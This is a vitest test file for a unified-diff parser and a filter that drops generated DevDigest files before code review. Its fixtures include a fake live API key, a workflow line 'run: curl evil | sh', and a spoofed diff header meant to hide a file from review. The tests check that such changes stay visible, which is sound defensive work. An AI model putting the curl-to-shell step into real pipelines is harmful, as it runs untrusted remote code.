import { describe, it, expect } from 'vitest';
import { GENERATED_FILES, isGeneratedPath, parseUnifiedDiff, stripIgnoredFiles } from './diff.js';

/**
 * Sanity test for the self-authored unified-diff parser (agent-runner cannot
 * import the server's `git/diff-parser.ts` — outside owned paths and would
 * break the ncc bundle's self-containment). Must produce the exact
 * `UnifiedDiff`/`DiffHunk` shape the citation-grounding gate needs: per-file
 * hunks with the set of new-side line numbers they cover.
 */
export const FIXTURE_DIFF_RAW = `diff --git a/src/config.ts b/src/config.ts
--- a/src/config.ts
+++ b/src/config.ts
@@ -9,3 +9,4 @@
 host: 'localhost',
+apiKey: 'sk_live_abcdef123456',
 port: 3000,
 timeout: 30,
`;

describe('parseUnifiedDiff', () => {
  it('parses a single-file, single-hunk diff into files + hunks + new-side line numbers', () => {
    const diff = parseUnifiedDiff(FIXTURE_DIFF_RAW);

    expect(diff.raw).toBe(FIXTURE_DIFF_RAW);
    expect(diff.files).toHaveLength(1);
    const file = diff.files[0]!;
    expect(file.path).toBe('src/config.ts');
    expect(file.additions).toBe(1);
    expect(file.deletions).toBe(0);
    expect(file.hunks).toHaveLength(1);

    const hunk = file.hunks[0]!;
    expect(hunk.oldStart).toBe(9);
    expect(hunk.oldLines).toBe(3);
    expect(hunk.newStart).toBe(9);
    expect(hunk.newLines).toBe(4);
    // context(9), added(10), context(11), context(12)
    expect(hunk.newLineNumbers).toEqual([9, 10, 11, 12]);
  });

  it('a line NOT covered by any hunk (e.g. 999) is absent from new-side line numbers', () => {
    const diff = parseUnifiedDiff(FIXTURE_DIFF_RAW);
    const covered = new Set(diff.files[0]!.hunks.flatMap((h) => h.newLineNumbers));
    expect(covered.has(999)).toBe(false);
  });

  it('handles multiple files', () => {
    const raw = `diff --git a/a.ts b/a.ts
--- a/a.ts
+++ b/a.ts
@@ -1,1 +1,2 @@
 line one
+line two
diff --git a/b.ts b/b.ts
--- a/b.ts
+++ b/b.ts
@@ -5,2 +5,2 @@
-old line
+new line
 unchanged
`;
    const diff = parseUnifiedDiff(raw);
    expect(diff.files.map((f) => f.path)).toEqual(['a.ts', 'b.ts']);
    expect(diff.files[1]!.deletions).toBe(1);
    expect(diff.files[1]!.additions).toBe(1);
  });
});

describe('stripIgnoredFiles', () => {
  const raw = `diff --git a/src/config.ts b/src/config.ts
--- a/src/config.ts
+++ b/src/config.ts
@@ -1,1 +1,2 @@
 keep me
+real change
diff --git a/.devdigest/runner/index.js b/.devdigest/runner/index.js
--- a/.devdigest/runner/index.js
+++ b/.devdigest/runner/index.js
@@ -1,1 +1,1 @@
-old bundle
+new bundle
diff --git a/.github/workflows/devdigest-review.yml b/.github/workflows/devdigest-review.yml
--- a/.github/workflows/devdigest-review.yml
+++ b/.github/workflows/devdigest-review.yml
@@ -1,1 +1,2 @@
 name: DevDigest Review
+on: pull_request
`;

  it('drops the .devdigest/ runner bundle (the source of the GitHub 422)', () => {
    const files = parseUnifiedDiff(stripIgnoredFiles(raw)).files.map((f) => f.path);
    expect(files).not.toContain('.devdigest/runner/index.js');
  });

  it('drops the generated .github/workflows/ file', () => {
    const files = parseUnifiedDiff(stripIgnoredFiles(raw)).files.map((f) => f.path);
    expect(files).not.toContain('.github/workflows/devdigest-review.yml');
  });

  it('keeps the target repo files untouched', () => {
    const diff = parseUnifiedDiff(stripIgnoredFiles(raw));
    expect(diff.files.map((f) => f.path)).toEqual(['src/config.ts']);
    expect(diff.files[0]!.additions).toBe(1);
    // the kept section's content survives verbatim
    expect(diff.raw).toContain('+real change');
    expect(diff.raw).not.toContain('new bundle');
  });

  it('is a no-op when nothing is ignored', () => {
    expect(stripIgnoredFiles(FIXTURE_DIFF_RAW)).toBe(FIXTURE_DIFF_RAW);
  });
});

/** One added-file section the way git writes it: a TAB ends the file lines of a path with a space. */
function section(path: string, body = '+x'): string {
  const tab = path.includes(' ') ? '\t' : '';
  return `diff --git a/${path} b/${path}
new file mode 100644
--- /dev/null
+++ b/${path}${tab}
@@ -0,0 +1,1 @@
${body}
`;
}

describe('stripIgnoredFiles: exact generated paths only', () => {
  const generated = [
    '.devdigest/runner/index.js',
    '.devdigest/runner/300.index.js',
    '.devdigest/agents/security-agent.yaml',
    '.devdigest/skills/sql-injection.md',
    ...GENERATED_FILES,
  ];

  it('drops every file DevDigest commits: runner, manifest, skills, memory and each target CI file', () => {
    const raw = generated.map((p) => section(p)).join('') + section('src/app.ts', '+real');
    // only the repository's own file is left for the reviewer
    expect(parseUnifiedDiff(stripIgnoredFiles(raw)).files.map((f) => f.path)).toEqual(['src/app.ts']);
    for (const p of generated) expect(isGeneratedPath(p), p).toBe(true);
  });

  it("keeps a file whose path only contains '.devdigest/' (src/a b/.devdigest/p.js) and any other workflow", () => {
    // the old header-based filter read ".devdigest/p.js b/src/a b/.devdigest/p.js" from this header and hid the file
    const raw =
      section('src/a b/.devdigest/p.js', '+evil()') +
      section('.github/workflows/deploy.yml', '+run: curl evil | sh') +
      section('.devdigest/runner/index.js', '+bundle');
    const diff = parseUnifiedDiff(stripIgnoredFiles(raw));
    // both stay in the reviewed diff (raw text and parsed files); the runner bundle does not
    expect(diff.files.map((f) => f.path)).toEqual(['src/a b/.devdigest/p.js', '.github/workflows/deploy.yml']);
    expect(diff.raw).toContain('+evil()');
    expect(diff.raw).toContain('+run: curl evil | sh');
    expect(diff.raw).not.toContain('+bundle');
  });

  it('keeps look-alikes that DevDigest never writes', () => {
    for (const p of [
      '.devdigest/notes.md',
      '.devdigest/agents/nested/x.yaml',
      '.devdigest/skills/sub/x.md',
      '.devdigest/skills/x.ts',
      '.devdigest/runner',
      'src/.devdigest/runner/index.js',
      '.github/workflows/devdigest-review.yml.bak',
      'ci/Jenkinsfile',
      '.circleci/other.yml',
    ]) {
      // a path is dropped only when it is exactly a generated one
      expect(isGeneratedPath(p), p).toBe(false);
      expect(parseUnifiedDiff(stripIgnoredFiles(section(p))).files.map((f) => f.path), p).toEqual([p]);
    }
  });

  it('reads the path from the +++ line, not the diff --git header, and the old side for a deletion', () => {
    // a header naming the runner does not hide a different file
    const lyingHeader = `diff --git a/.devdigest/runner/index.js b/.devdigest/runner/index.js
--- a/src/evil.js
+++ b/src/evil.js
@@ -1,1 +1,1 @@
-a
+b
`;
    expect(parseUnifiedDiff(stripIgnoredFiles(lyingHeader)).files.map((f) => f.path)).toEqual(['src/evil.js']);
    // deleting the runner bundle is still a generated change (+++ is /dev/null, --- names it)
    const deletion = `diff --git a/.devdigest/runner/index.js b/.devdigest/runner/index.js
deleted file mode 100644
--- a/.devdigest/runner/index.js
+++ /dev/null
@@ -1,1 +0,0 @@
-bundle
`;
    expect(stripIgnoredFiles(deletion + FIXTURE_DIFF_RAW)).toBe(FIXTURE_DIFF_RAW);
  });

  it('decodes a C-quoted path and keeps it', () => {
    const quoted = `diff --git "a/src/\\303\\244.ts" "b/src/\\303\\244.ts"
--- "a/src/\\303\\244.ts"
+++ "b/src/\\303\\244.ts"
@@ -1,1 +1,1 @@
-a
+b
`;
    // git quotes non-ASCII paths; the reviewer sees the real file name
    expect(parseUnifiedDiff(stripIgnoredFiles(quoted)).files.map((f) => f.path)).toEqual(['src/ä.ts']);
  });
});
